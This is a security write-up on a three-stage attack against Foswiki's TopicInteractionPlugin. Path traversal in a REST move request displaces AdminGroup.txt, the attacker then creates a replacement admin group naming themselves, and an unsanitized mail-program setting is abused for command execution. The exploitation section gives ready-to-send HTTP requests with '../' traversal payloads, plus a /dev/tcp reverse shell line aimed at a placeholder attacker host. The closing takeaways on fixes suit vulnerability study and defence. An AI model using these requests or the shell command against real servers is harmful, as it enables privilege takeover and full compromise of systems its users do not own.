# Wiki REST Endpoint Path Traversal to Admin Privilege Escalation and RCE

## Overview

Wiki platforms exposing REST endpoints for file mgmt (move/rename on topic attachments) susceptible to traversal when `filename` not canonicalized. In Foswiki's TopicInteractionPlugin, `filename` in move/rename accepts `../` → auth low-priv user moves arbitrary files.

Critical: traversal here is **destructive**, not for reading. Attacker **displaces authorization file** — moves `AdminGroup.txt` away, creates replacement granting self admin.

Three vulns compose chain:
1. **Path traversal in REST move** — moves `AdminGroup.txt` out
2. **Missing access control on AdminGroup creation** — allows creation when absent
3. **Unsanitized admin config field** — mail program path executed as shell command

Severity: **P1 — unauth-to-RCE via low-priv account**.

---

## Indicators of Vulnerability

- Wiki stores page data as flat `.txt` under `data/<Web>/<Topic>.txt`
- REST endpoint for file move/rename on attachments
- `filename` not validated against canonical base
- Admin membership defined by wiki page not DB record — removing breaks authz
- Admin config allows setting path to system binary (mail program, diff tool)

```bash
# Foswiki fingerprints
/bin/view/, /bin/edit/, /bin/save/
GET /bin/view/System/TopicInteractionPlugin
POST /bin/rest/TopicInteractionPlugin/move
GET /bin/view/System/InstalledPlugins
```

---

## Exploitation

### Stage 1 — Displace Authorization File

REST move accepts `filename` to locate source. Traversal escapes attachment dir → targets `data/Main/AdminGroup.txt`. Moves to benign dest attacker controls.

Not read — **destructive displacement**. Legitimate admins lose admin access while file absent.

### Stage 2 — Create Attacker-Controlled Replacement AdminGroup

With original `AdminGroup` gone, creation check fails open. Attacker creates new `AdminGroup` with own username in `GROUP`.

Next request → platform reads new page → grants attacker admin.

### Stage 3 — RCE via Admin Configuration Interface

As admin, navigate to `/bin/configure`. Mail program binary path passed to shell unsanitized. Set to arbitrary command → trigger mail action → executes as web server user.

---

## Requests

### Step 1: Move AdminGroup (Path Traversal)

```http
POST /bin/rest/TopicInteractionPlugin/move HTTP/1.1
Host: target.example.com
Cookie: FOSWIKISID=<session>
Content-Type: application/x-www-form-urlencoded

topic=Sandbox.TestTopic&filename=../../../data/Main/AdminGroup.txt&destination=Sandbox.TestTopic
```

### Step 2: Create New AdminGroup

```http
POST /bin/save/Main/AdminGroup HTTP/1.1
Host: target.example.com
Cookie: FOSWIKISID=<session>
Content-Type: application/x-www-form-urlencoded

text=   * Set GROUP = AttackerUsername
```

### Step 3: RCE via Mail Program Config

```
# https://target.example.com/bin/configure
# Set {MailProgram}:
/usr/bin/touch /tmp/pwned
# or:
/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1'
# Trigger by any mail action (registration, password reset, email notification)
```

---

## Validation

| Check | Confirms |
|---|---|
| `GET /bin/view/Main/AdminGroup` returns attacker in GROUP | Stage 2 — admin rights |
| `/tmp/pwned` exists post-mail trigger | Stage 3 — OS command exec |
| Reverse shell connects | Full RCE |

Impact: full server compromise, persistence, data exfil, lateral movement.

---

## Key Takeaways

1. **Path traversal as destructive primitive**: move/rename equally dangerous as read — displacing authz file may be more impactful.
2. **Authz files on FS = fragile**: group membership in wiki page → any write/move primitive bypasses authz.
3. **REST plugin endpoints inherit plugin trust**: treat any REST action accepting filename/path as traversal candidate.
4. **Admin config binary paths = RCE sinks**: platforms letting admins specify system binary paths = first target after admin access.
5. No single fix — three controls needed: path canonicalization on move, access control on page creation, sanitization on config binary paths.
